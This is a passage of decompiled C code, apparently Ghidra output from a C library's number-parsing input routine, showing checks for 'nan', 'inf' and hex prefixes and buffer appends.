        if ((uint)local_670 == 0) goto switchD_00423364_default;
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar15 = (ulong)*(byte *)ppppppuVar17;
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x42a4e1;
          uVar11 = FUN_00430d40(pppppppuVar31);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (uVar11 == 0xffffffff) goto switchD_00423364_default;
          uVar15 = (ulong)(uVar11 & 0xff);
        }
        pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 2);
        local_6d0 = 1;
        local_708 = (undefined8 *)CONCAT71(local_708._1_7_,1);
        iVar12 = 0;
        if (-1 < (int)(uint)local_670) {
          iVar12 = (uint)local_670;
        }
        local_670 = (uint *******)CONCAT44(local_670._4_4_,iVar12 + -1);
      }
      else {
        local_6d0 = 0;
        uVar15 = (ulong)local_650 & 0xff;
        pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 1);
        local_708 = (undefined8 *)((ulong)local_708 & 0xffffffffffffff00);
      }
      pppppppuVar41 = local_468;
      uVar16 = local_478._0_8_;
      iVar12 = *(int *)(local_680[0xe] + uVar15 * 4);
      uVar6 = local_478._8_8_;
      if (iVar12 == 0x6e) {
        if (local_478._8_8_ == local_478._0_8_) {
          if ((uint *******)local_478._8_8_ != (uint *******)0x0) {
            *(undefined8 *)(puVar34 + -8) = 0x42a3fb;
            cVar9 = FUN_0043e330(&local_468);
            if (cVar9 == '\0') {
              local_478 = (undefined1  [16])0x0;
            }
            else {
              pbVar18 = (byte *)((long)local_468 + (uVar6 - (long)pppppppuVar41));
              local_478._8_8_ = (byte *)(local_460 + (long)local_468);
              local_478._0_8_ = pbVar18 + 1;
              *pbVar18 = (byte)local_650;
            }
          }
        }
        else {
          local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
          *(byte *)uVar16 = (byte)local_650;
        }
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if ((uint)local_670 == 0) goto switchD_00423364_default;
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          bVar8 = *(byte *)ppppppuVar17;
          uVar15 = (ulong)(int)(uint)bVar8;
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x42a3bd;
          uVar11 = FUN_00430d40(pppppppuVar31);
          bVar8 = (byte)uVar11;
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (uVar11 == 0xffffffff) goto switchD_00423364_default;
          uVar15 = (ulong)(uVar11 & 0xff);
        }
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if (*(int *)(local_680[0xe] + uVar15 * 4) != 0x61) goto switchD_00423364_default;
        uVar16 = local_478._0_8_;
        if ((int)(uint)local_670 < 1) {
          if (local_478._0_8_ == local_478._8_8_) {
            *(undefined8 *)(puVar34 + -8) = 0x42a93f;
            FUN_004221c0(local_478,(int)(char)bVar8);
          }
          else {
            local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
            *(byte *)uVar16 = bVar8;
          }
          iVar13 = -1;
        }
        else {
          iVar13 = (uint)local_670 + -1;
          if (local_478._0_8_ == local_478._8_8_) {
            *(undefined8 *)(puVar34 + -8) = 0x42a4ad;
            FUN_004221c0(local_478,(int)(char)bVar8);
          }
          else {
            local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
            *(byte *)uVar16 = bVar8;
          }
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (iVar13 == 0) goto switchD_00423364_default;
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar15 = (ulong)*(byte *)ppppppuVar17;
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x42a465;
          uVar11 = FUN_00430d40(pppppppuVar31);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (uVar11 == 0xffffffff) goto switchD_00423364_default;
          uVar15 = (ulong)(uVar11 & 0xff);
        }
        pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 2);
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if (*(int *)(local_680[0xe] + uVar15 * 4) != 0x6e) goto switchD_00423364_default;
        uVar16 = local_478._0_8_;
        if (iVar13 < 1) {
          if (local_478._0_8_ == local_478._8_8_) {
            *(undefined8 *)(puVar34 + -8) = 0x42a4c1;
            FUN_004221c0(local_478,(int)(char)(byte)local_650);
          }
          else {
            local_478._0_8_ = (char *)(local_478._0_8_ + 1);
            *(byte *)uVar16 = (byte)local_650;
          }
          iVar13 = -1;
        }
        else {
          iVar13 = iVar13 + -1;
          if (local_478._0_8_ == local_478._8_8_) {
            *(undefined8 *)(puVar34 + -8) = 0x42a6c0;
            FUN_004221c0(local_478,(int)(char)(byte)local_650);
          }
          else {
            local_478._0_8_ = (char *)(local_478._0_8_ + 1);
            *(byte *)uVar16 = (byte)local_650;
          }
          if (iVar13 == 0) goto LAB_00426063;
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x42a7fc;
          iVar12 = FUN_00430d40(pppppppuVar31);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
          if (iVar12 == -1) goto LAB_0042a80b;
        }
        if ((uint)local_650 == 0x28) {
          pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 3);
          if (iVar13 < 0) {
            iVar13 = 0;
          }
          uVar16 = local_478._0_8_;
          iVar13 = iVar13 + -1;
          if (local_478._0_8_ == local_478._8_8_) {
            *(undefined8 *)(puVar34 + -8) = 0x42a7ef;
            FUN_004221c0(local_478,0x28);
          }
          else {
            local_478._0_8_ = (undefined1 *)(local_478._0_8_ + 1);
            *(undefined1 *)uVar16 = 0x28;
          }
          do {
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (iVar13 == 0) goto switchD_00423364_default;
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar11 = (uint)*(byte *)ppppppuVar17;
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x42a7a1;
              uVar11 = FUN_00430d40(pppppppuVar31);
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              if (uVar11 == 0xffffffff) goto switchD_00423364_default;
            }
            if ((0x19 < (uVar11 & 0xffffffdf) - 0x41) &&
               ((pppppppuVar41 = local_668, ppcVar43 = local_660, iVar12 = local_68c,
                0x36 < uVar11 - 0x29 ||
                ((0xffbffffffffe007eU >> ((ulong)(uVar11 - 0x29) & 0x3f) & 1) != 0))))
            goto switchD_00423364_default;
            pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
            iVar13 = iVar13 - (uint)(0 < iVar13);
            uVar16 = local_478._0_8_;
            if (local_478._0_8_ == local_478._8_8_) {
              *(undefined8 *)(puVar34 + -8) = 0x42a7dc;
              FUN_004221c0(local_478,uVar11);
            }
            else {
              local_478._0_8_ = (undefined1 *)(local_478._0_8_ + 1);
              *(char *)uVar16 = (char)uVar11;
            }
          } while (uVar11 != 0x29);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,0x29);
          pppppppuVar30 = (uint *******)local_478._0_8_;
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x426f81;
          FUN_00431cd0(pppppppuVar31,(ulong)local_650 & 0xff);
          pppppppuVar30 = (uint *******)local_478._0_8_;
        }
      }
      else {
        if (iVar12 != 0x69) {
          if (((uint)local_670 == 0) || ((uint)local_650 != 0x30)) {
            local_6b8 = (uint *******)CONCAT71(local_6b8._1_7_,0x65);
            local_688 = (uint *******)((ulong)local_688 & 0xffffffffffffff00);
          }
          else {
            if (local_478._8_8_ == local_478._0_8_) {
              *(undefined8 *)(puVar34 + -8) = 0x42a569;
              FUN_004221c0(local_478,0x30);
            }
            else {
              local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
              *(byte *)uVar16 = 0x30;
            }
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar15 = (ulong)*(byte *)ppppppuVar17;
              local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
LAB_0042351b:
              pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 1);
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x42a85b;
              uVar11 = FUN_00430d40();
              local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
              if (uVar11 != 0xffffffff) {
                uVar15 = (ulong)(uVar11 & 0xff);
                goto LAB_0042351b;
              }
              local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
              uVar15 = 0xff;
            }
            iVar12 = *(int *)(local_680[0xe] + uVar15 * 4);
            uVar16 = local_478._0_8_;
            if ((int)(uint)local_670 < 1) {
              if (iVar12 == 0x78) {
                local_670 = (uint *******)CONCAT44(local_670._4_4_,0xffffffff);
                goto LAB_00427221;
              }
              local_6b8 = (uint *******)CONCAT71(local_6b8._1_7_,0x65);
              local_688 = (uint *******)CONCAT71(local_688._1_7_,1);
              local_670 = (uint *******)CONCAT44(local_670._4_4_,0xffffffff);
            }
            else {
              iVar13 = (uint)local_670 + -1;
              local_670 = (uint *******)CONCAT44(local_670._4_4_,iVar13);
              if (iVar12 == 0x78) {
                pppppppuVar41 = local_668;
                ppcVar43 = local_660;
                iVar12 = local_68c;
                if (iVar13 == 0) goto switchD_00423364_default;
LAB_00427221:
                if (local_478._0_8_ == local_478._8_8_) {
                  *(undefined8 *)(puVar34 + -8) = 0x42a699;
                  FUN_004221c0(local_478,(int)(char)(byte)local_650);
                }
                else {
                  local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
                  *(byte *)uVar16 = (byte)local_650;
                }
                local_690 = local_690 & 0xffffff7f | 0x800;
                if ((uint)local_650 == -1) {
                  *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
                }
                else {
                  ppppppuVar17 = pppppppuVar31[1];
                  if (ppppppuVar17 < pppppppuVar31[2]) {
                    pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                    local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
                  }
                  else {
                    *(undefined8 *)(puVar34 + -8) = 0x42a641;
                    iVar12 = FUN_00430d40(pppppppuVar31);
                    local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
                    if (iVar12 == -1) {
                      local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
                      goto LAB_0042728a;
                    }
                  }
                  pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 1);
                }
LAB_0042728a:
                local_6b8 = (uint *******)CONCAT71(local_6b8._1_7_,0x70);
                local_688 = (uint *******)((ulong)local_688 & 0xffffffffffffff00);
                iVar12 = 0;
                if (-1 < (int)(uint)local_670) {
                  iVar12 = (uint)local_670;
                }
                local_670 = (uint *******)CONCAT44(local_670._4_4_,iVar12 + -1);
              }
              else {
                local_6b8 = (uint *******)CONCAT71(local_6b8._1_7_,0x65);
                local_688 = (uint *******)CONCAT71(local_688._1_7_,1);
              }
            }
          }
          if ((uint *******)local_478._0_8_ != (uint *******)0x0) {
            uVar15 = (ulong)local_650 & 0xffffffff;
            local_6b0 = (uint *******)((ulong)local_6b0 & 0xffffffffffffff00);
            local_678 = (uint *******)((ulong)local_678 & 0xffffffffffffff00);
            local_6f0 = CONCAT44(local_6f0._4_4_,local_690) & 0xffffffff00000800;
            pppppppuVar30 = (uint *******)local_478._0_8_;
            pppppppuVar42 = pppppppuVar39;
            iVar12 = (uint)local_670;
LAB_004235fc:
            pppppppuVar39 = local_468;
            uVar11 = (uint)uVar15;
            bVar8 = (byte)uVar15;
            if (uVar11 - 0x30 < 10) {
              if (pppppppuVar30 == (uint *******)local_478._8_8_) {
                *(undefined8 *)(puVar34 + -8) = 0x427cc5;
                local_650 = pppppppuVar30;
                cVar9 = FUN_0043e330();
                if (cVar9 != '\0') {
                  pbVar18 = (byte *)((long)local_468 + ((long)local_650 - (long)pppppppuVar39));
                  local_478._8_8_ = (byte *)(local_460 + (long)local_468);
                  local_478._0_8_ = pbVar18 + 1;
                  *pbVar18 = bVar8;
                  goto joined_r0x00427d02;
                }
                local_478 = (undefined1  [16])0x0;
                if (iVar12 == 0) goto LAB_004244ea;
              }
              else {
                local_478._0_8_ = (byte *)((long)pppppppuVar30 + 1);
                *(byte *)pppppppuVar30 = bVar8;
joined_r0x00427d02:
                if (iVar12 == 0) {
                  local_670 = (uint *******)((ulong)local_670 & 0xffffffff00000000);
                  local_650._4_4_ = (undefined4)((ulong)local_650 >> 0x20);
                  local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                  local_688._1_7_ = (undefined7)((ulong)local_688 >> 8);
                  local_688 = (uint *******)CONCAT71(local_688._1_7_,1);
                  pppppppuVar30 = (uint *******)local_478._0_8_;
                  cVar9 = (byte)local_678;
                  goto LAB_0042369e;
                }
              }
              local_688 = (uint *******)CONCAT71(local_688._1_7_,1);
            }
            else {
              if ((byte)local_678 == '\0') {
                if (((int)local_6f0 == 0) ||
                   ((*(byte *)(local_680[0xd] + 1 + (long)(int)uVar11 * 2) & 0x10) == 0)) {
                  if (((char)local_688 == '\0') ||
                     ((byte)local_6b8 != *(byte *)(local_680[0xe] + (uVar15 & 0xff) * 4)))
                  goto LAB_00424bcf;
                  if (pppppppuVar30 == (uint *******)local_478._8_8_) {
                    *(undefined8 *)(puVar34 + -8) = 0x42883e;
                    FUN_004221c0(local_478,(int)(char)(byte)local_6b8);
                  }
                  else {
                    local_478._0_8_ = (byte *)((long)pppppppuVar30 + 1);
                    *(byte *)pppppppuVar30 = (byte)local_6b8;
                  }
                  uVar36 = (char)local_688;
                  local_688 = (uint *******)((ulong)local_688 & 0xffffffffffffff00);
                  local_6b0 = (uint *******)CONCAT71(local_6b0._1_7_,uVar36);
                  local_678 = (uint *******)CONCAT71(local_678._1_7_,uVar36);
                }
                else {
                  if (pppppppuVar30 == (uint *******)local_478._8_8_) {
                    *(undefined8 *)(puVar34 + -8) = 0x42867f;
                    FUN_004221c0(local_478,(int)(char)bVar8);
                  }
                  else {
                    local_478._0_8_ = (byte *)((long)pppppppuVar30 + 1);
                    *(byte *)pppppppuVar30 = bVar8;
                  }
                  local_688 = (uint *******)CONCAT71(local_688._1_7_,1);
                }
LAB_0042365b:
                if (iVar12 == 0) {
                  local_670 = (uint *******)((ulong)local_670 & 0xffffffff00000000);
                  local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                  pppppppuVar30 = (uint *******)local_478._0_8_;
                  cVar9 = (byte)local_678;
                  goto LAB_0042369e;
                }
              }
              else {
                if ((*(byte *)((long)pppppppuVar30 + -1) == (byte)local_6b8) &&
                   ((uVar11 - 0x2b & 0xfffffffd) == 0)) {
                  if (pppppppuVar30 != (uint *******)local_478._8_8_) {
                    local_478._0_8_ = (byte *)((long)pppppppuVar30 + 1);
                    *(byte *)pppppppuVar30 = bVar8;
                    if (iVar12 != 0) goto LAB_004235c4;
LAB_00426239:
                    local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                    local_670 = (uint *******)((ulong)local_670 & 0xffffffff00000000);
                    pppppppuVar30 = (uint *******)local_478._0_8_;
                    cVar9 = (byte)local_678;
                    goto LAB_0042369e;
                  }
                  *(undefined8 *)(puVar34 + -8) = 0x42a32a;
                  FUN_004221c0(local_478,uVar15);
                  if (iVar12 == 0) goto LAB_00426239;
                  goto LAB_004235c4;
                }
LAB_00424bcf:
                bVar8 = *local_710;
                if (iVar12 < 0) {
                  if ((byte)local_6b0 == '\0') {
                    iVar13 = 0x7fffffff;
LAB_00426a92:
                    pbVar18 = local_710;
                    if (uVar11 != bVar8) {
                      if (bVar8 == 0) goto LAB_00426d67;
                      pppppppuVar39 = local_6c0;
                      if ((local_690 & 0x80) != 0) goto LAB_00426c6b;
                      goto LAB_00426103;
                    }
                    do {
                      uVar11 = (uint)uVar15;
                      pbVar18 = pbVar18 + 1;
                      if (*pbVar18 == 0) {
                        bVar8 = *local_710;
                        if (bVar8 != 0) goto LAB_00426b30;
                        if (iVar12 < 1) goto LAB_00426b9f;
                        if (iVar13 != 0) {
                          local_6b0 = (uint *******)CONCAT71(local_6b0._1_7_,1);
                          iVar12 = iVar13;
                          goto LAB_004235c4;
                        }
                        local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                        local_670 = (uint *******)((ulong)local_670 & 0xffffffff00000000);
                        local_6b0 = (uint *******)CONCAT71(local_6b0._1_7_,1);
                        goto LAB_0042b3f4;
                      }
                      if (iVar13 == 0) goto LAB_00426c0b;
                      ppppppuVar17 = pppppppuVar31[1];
                      if (ppppppuVar17 < pppppppuVar31[2]) {
                        pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                        uVar15 = (ulong)*(byte *)ppppppuVar17;
                      }
                      else {
                        *(undefined8 *)(puVar34 + -8) = 0x426af6;
                        uVar11 = FUN_00430d40();
                        uVar15 = (ulong)uVar11;
                        if (uVar11 == 0xffffffff) {
                          uVar15 = 0xffffffff;
                          local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
                          if (*pbVar18 != 0) goto LAB_00426c0b;
                          bVar8 = *local_710;
                          uVar11 = 0xffffffff;
                          if (bVar8 != 0) goto LAB_00426b30;
                          local_670 = (uint *******)CONCAT44(local_670._4_4_,iVar12);
                          local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
                          if (iVar12 < 1) {
                            local_6b0 = (uint *******)CONCAT71(local_6b0._1_7_,1);
                            if (iVar12 != 0) goto LAB_00423683;
                            goto LAB_0042b3f4;
                          }
                          local_670 = (uint *******)CONCAT44(local_670._4_4_,iVar13);
                          local_6b0 = (uint *******)CONCAT71(local_6b0._1_7_,1);
                          goto LAB_00423683;
                        }
                      }
                      pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
                      iVar13 = iVar13 + -1;
                      uVar11 = (uint)uVar15;
                    } while (uVar11 == *pbVar18);
                    if (*pbVar18 == 0) {
                      bVar8 = *local_710;
LAB_00426d67:
                      if (bVar8 != 0) {
LAB_00426b30:
                        local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                        pbVar18 = local_710;
                        local_6b0 = pppppppuVar31;
                        local_670 = pppppppuVar42;
                        do {
                          uVar16 = local_478._0_8_;
                          if (local_478._0_8_ == local_478._8_8_) {
                            if ((byte *)local_478._0_8_ != (byte *)0x0) {
                              local_718 = local_468;
                              *(undefined8 *)(puVar34 + -8) = 0x426bca;
                              cVar9 = FUN_0043e330();
                              if (cVar9 == '\0') {
                                local_478 = (undefined1  [16])0x0;
                              }
                              else {
                                lVar40 = uVar16 - (long)local_718;
                                local_478._8_8_ = (byte *)(local_460 + (long)local_468);
                                local_478._0_8_ = (byte *)((long)local_468 + lVar40 + 1);
                                *(byte *)((long)local_468 + lVar40) = bVar8;
                              }
                            }
                          }
                          else {
                            local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
                            *(byte *)uVar16 = bVar8;
                          }
                          bVar8 = pbVar18[1];
                          pbVar18 = pbVar18 + 1;
                        } while (bVar8 != 0);
                        uVar11 = (uint)local_650;
                        pppppppuVar31 = local_6b0;
                        pppppppuVar42 = local_670;
                      }
                      if (0 < iVar12) {
                        iVar12 = iVar13;
                      }
LAB_00426b9f:
                      local_6b0 = (uint *******)CONCAT71(local_6b0._1_7_,1);
                      goto LAB_0042365b;
                    }
LAB_00426c0b:
                    uVar11 = (uint)uVar15;
                    if ((local_690 & 0x80) == 0) goto LAB_00426103;
                    lVar40 = (long)pbVar18 - (long)local_710;
                    lVar26 = 0;
                    pppppppuVar39 = local_6c0;
                    if (lVar40 < 1) {
                      if (pbVar18 != local_710) goto LAB_00426103;
LAB_00426c6b:
                      uVar11 = (uint)uVar15;
                      if ((*(byte *)pppppppuVar39 == uVar11) && (-1 < iVar13)) {
                        local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
                        do {
                          uVar11 = (uint)uVar15;
                          pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 1);
                          if ((*(byte *)pppppppuVar39 == 0) || (iVar13 == 0)) break;
                          ppppppuVar17 = pppppppuVar31[1];
                          if (ppppppuVar17 < pppppppuVar31[2]) {
                            pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                            uVar15 = (ulong)*(byte *)ppppppuVar17;
                          }
                          else {
                            *(undefined8 *)(puVar34 + -8) = 0x426cdb;
                            uVar11 = FUN_00430d40();
                            uVar15 = (ulong)uVar11;
                            if (uVar11 == 0xffffffff) {
                              local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
                              uVar11 = 0xffffffff;
                              iVar12 = (uint)local_650;
                              goto LAB_00426113;
                            }
                          }
                          pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
                          iVar13 = iVar13 + -1;
                          uVar11 = (uint)uVar15;
                        } while (uVar11 == *(byte *)pppppppuVar39);
                        iVar12 = (uint)local_650;
                      }
                    }
                    else {
                      do {
                        if (*(byte *)pppppppuVar39 != local_710[lVar26]) break;
                        pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 1);
                        lVar26 = (long)pppppppuVar39 - (long)local_6c0;
                      } while (lVar26 < lVar40);
                      if (lVar40 == lVar26) goto LAB_00426c6b;
                    }
LAB_00426113:
                    if (*(byte *)pppppppuVar39 == 0) {
                      bVar8 = *(byte *)local_6c0;
                      if (bVar8 != 0) {
                        local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                        pppppppuVar39 = local_6c0;
                        local_718 = pppppppuVar31;
                        local_670 = pppppppuVar42;
                        do {
                          uVar16 = local_478._0_8_;
                          if (local_478._0_8_ == local_478._8_8_) {
                            if ((byte *)local_478._0_8_ != (byte *)0x0) {
                              local_728 = local_468;
                              *(undefined8 *)(puVar34 + -8) = 0x4261b7;
                              cVar9 = FUN_0043e330();
                              if (cVar9 == '\0') {
                                local_478 = (undefined1  [16])0x0;
                              }
                              else {
                                lVar40 = uVar16 - (long)local_728;
                                local_478._8_8_ = (byte *)(local_460 + (long)local_468);
                                local_478._0_8_ = (byte *)((long)local_468 + lVar40 + 1);
                                *(byte *)((long)local_468 + lVar40) = bVar8;
                              }
                            }
                          }
                          else {
                            local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
                            *(byte *)uVar16 = bVar8;
                          }
                          bVar8 = *(byte *)((long)pppppppuVar39 + 1);
                          pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 1);
                        } while (bVar8 != 0);
                        uVar11 = (uint)local_650;
                        pppppppuVar31 = local_718;
                        pppppppuVar42 = local_670;
                      }
                      if (0 < iVar12) {
                        iVar12 = iVar13;
                      }
                      goto LAB_0042365b;
                    }
                  }
                  else {
                    iVar13 = 0x7fffffff;
                    if (bVar8 == 0) goto LAB_00423664;
LAB_00426103:
                    pppppppuVar39 = local_6c0;
                    if (local_6c0 != (uint *******)0x0) goto LAB_00426113;
                  }
                  local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                  local_670 = (uint *******)CONCAT44(local_670._4_4_,iVar12);
                  cVar9 = (byte)local_678;
                  if (uVar11 == 0xffffffff) {
LAB_0042b3f4:
                    pppppppuVar30 = (uint *******)local_478._0_8_;
                    cVar9 = (byte)local_678;
                  }
                  else {
                    pppppppuVar42 = (uint *******)((long)pppppppuVar42 + -1);
                    *(undefined8 *)(puVar34 + -8) = 0x42b4b0;
                    FUN_00431cd0(pppppppuVar31,uVar11 & 0xff);
                    pppppppuVar30 = (uint *******)local_478._0_8_;
                  }
                  goto LAB_0042369e;
                }
                iVar13 = iVar12;
                if ((byte)local_6b0 == '\0') goto LAB_00426a92;
                if (bVar8 != 0) goto LAB_00426103;
                if (iVar12 == 0) {
                  local_670 = (uint *******)((ulong)local_670 & 0xffffffff00000000);
                  local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                  cVar9 = (byte)local_678;
                  goto LAB_0042369e;
                }
              }
LAB_00423664:
              if (uVar11 == 0xffffffff) {
                local_670 = (uint *******)CONCAT44(local_670._4_4_,iVar12);
LAB_00423683:
                *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
                local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
                pppppppuVar30 = (uint *******)local_478._0_8_;
                cVar9 = (byte)local_678;
                goto LAB_0042369e;
              }
            }
LAB_004235c4:
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar15 = (ulong)*(byte *)ppppppuVar17;
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x4269a6;
              uVar11 = FUN_00430d40();
              uVar15 = (ulong)uVar11;
              if (uVar11 == 0xffffffff) goto code_r0x004269b1;
            }
            pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
            iVar12 = iVar12 - (uint)(0 < iVar12);
            pppppppuVar30 = (uint *******)local_478._0_8_;
            if ((uint *******)local_478._0_8_ == (uint *******)0x0) goto LAB_004244ea;
            goto LAB_004235fc;
          }
          goto LAB_004244ea;
        }
        if (local_478._8_8_ == local_478._0_8_) {
          *(undefined8 *)(puVar34 + -8) = 0x42b1ee;
          FUN_004221c0(local_478,(int)(char)(byte)local_650);
        }
        else {
          local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
          *(byte *)uVar16 = (byte)local_650;
        }
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if ((uint)local_670 == 0) goto switchD_00423364_default;
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          bVar8 = *(byte *)ppppppuVar17;
          uVar15 = (ulong)(int)(uint)bVar8;
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x42b1b9;
          uVar11 = FUN_00430d40(pppppppuVar31);
          bVar8 = (byte)uVar11;
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (uVar11 == 0xffffffff) goto switchD_00423364_default;
          uVar15 = (ulong)(uVar11 & 0xff);
        }
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if (*(int *)(local_680[0xe] + uVar15 * 4) != 0x6e) goto switchD_00423364_default;
        uVar16 = local_478._0_8_;
        if ((int)(uint)local_670 < 1) {
          if (local_478._8_8_ == local_478._0_8_) {
            *(undefined8 *)(puVar34 + -8) = 0x428463;
            FUN_004221c0(local_478,(int)(char)bVar8);
          }
          else {
            local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
            *(byte *)uVar16 = bVar8;
          }
          iVar13 = -1;
        }
        else {
          iVar13 = (uint)local_670 + -1;
          if (local_478._8_8_ == local_478._0_8_) {
            *(undefined8 *)(puVar34 + -8) = 0x42a241;
            FUN_004221c0(local_478,(int)(char)bVar8);
          }
          else {
            local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
            *(byte *)uVar16 = bVar8;
          }
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (iVar13 == 0) goto switchD_00423364_default;
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar15 = (ulong)*(byte *)ppppppuVar17;
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x42b20e;
          uVar11 = FUN_00430d40(pppppppuVar31);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (uVar11 == 0xffffffff) goto switchD_00423364_default;
          uVar15 = (ulong)(uVar11 & 0xff);
        }
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if (*(int *)(local_680[0xe] + uVar15 * 4) != 0x66) goto switchD_00423364_default;
        uVar16 = local_478._0_8_;
        if (iVar13 < 1) {
          if (local_478._0_8_ == local_478._8_8_) {
            *(undefined8 *)(puVar34 + -8) = 0x42b19c;
            FUN_004221c0(local_478,(int)(char)(byte)local_650);
          }
          else {
            local_478._0_8_ = (char *)(local_478._0_8_ + 1);
            *(byte *)uVar16 = (byte)local_650;
          }
          iVar13 = -1;
        }
        else {
          iVar13 = iVar13 + -1;
          if (local_478._0_8_ == local_478._8_8_) {
